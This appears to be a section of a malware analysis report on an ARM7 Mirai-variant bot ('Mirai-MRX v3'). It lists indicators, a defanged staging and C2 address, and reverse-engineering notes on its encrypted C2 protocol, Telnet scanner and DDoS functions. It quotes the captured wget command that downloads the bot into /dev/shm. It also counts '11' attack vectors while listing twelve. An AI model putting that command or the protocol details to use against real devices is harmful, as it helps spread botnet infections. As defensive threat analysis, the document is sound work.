# 13 — Mirai-MRX v3 ARM7 Bot (`.zkd` — `204.10.161[.]68:8443`)

## Summary
**Mirai-MRX v3** botnet (`1e8f80b3d7392e35_zkd_arm7.elf`, `656,764 B`), compiled **not stripped** with `GCC (Ubuntu 11.4.0-1ubuntu1~22.04.3)` and statically linked with `glibc`. Captured via Telnet (`wget -q -T 20 -t 1 -O /dev/shm/.zkd http://204.10.161[.]68/bot.arm7`, with fallbacks `/tmp/.zkd` and `/var/tmp/.zkd`) on `2026-12-06T00:42:50 UTC`.

## Indicators (IoC)
- **SHA-256**: `1e8f80b3d7392e3565f40f3bc92503b106cb11a60f6f26d921b4d46ac50c0d04`
- **Architecture**: ELF 32-bit LSB ARM EABI5, static, **not stripped** (`BuildID a8a8a34a0a63612e3885461d57545dbab6b05046`)
- **Staging & C2**: `204.10.161[.]68` — HTTP staging `/bot.arm7`, C2 TCP port **`8443`** (`srv_addr._2_2_ = 0xfb20` in `resolve_cnc_addr`, big-endian `0x20fb = 8443`)

## Static Reverse Engineering (`Ghidra 11.4.3`, `1,017` functions)
Full decompilation in `decompiled/1e8f80b3d7392e35_zkd_arm7.c` (`87,443` lines). Since the binary is not stripped, all the original symbols were extracted:

### 1. Encrypted C2 protocol `MRX3`
- **`mrx_build_handshake` (`0x1bfc4`)**: builds the handshake packet with magic **`0x3358524d`** (ASCII `"MRX3"`) + version `0x0403` + FNV-like checksum (`* 0x1b3`).
- **`mrx_rng_init` (`0x1bcf0`) & `mrx_crypt` (`0x1be84`)**: custom stream cipher based on an Xorshift128 PRNG initialized with the constants `0x9e3779b9`, `0x243f6a88`, `0x27d4eb2f`, `0xc2b2ae35` and the FNV prime `0x1000193`.
- **`send_frame` (`0x11164`)**: wraps each message with a 6-byte header (`tx_seq` uint32 + `len` uint16) encrypted via `mrx_crypt` when `crypto_ready != 0`.

### 2. Integrated Mirai modules
- **String obfuscation**: `table_init` (`0x1ad48`) + `toggle_obf` (`0x1acb8`) with a 4-byte XOR on `table_key`.
- **Anti-debug & single-instance**: `anti_gdb_entry` (`0x110e0`), `ensure_single_instance` (`0x1124c`).
- **Killer & Scanner**: `killer_init` (`0x18188`), `killer_kill_by_port` (`0x17bf4`), `scanner_init` (`0x193b0`, `6,388 B` of Telnet brute-force code).
- **11 DDoS vectors**: `attack_app_http`, `attack_app_cfnull`, `attack_app_proxy`, `attack_tcp_syn`, `attack_tcp_ack`, `attack_tcp_stomp`, `attack_udp_generic`, `attack_udp_vse`, `attack_udp_dns`, `attack_udp_plain`, `attack_gre_ip`, `attack_gre_eth`.
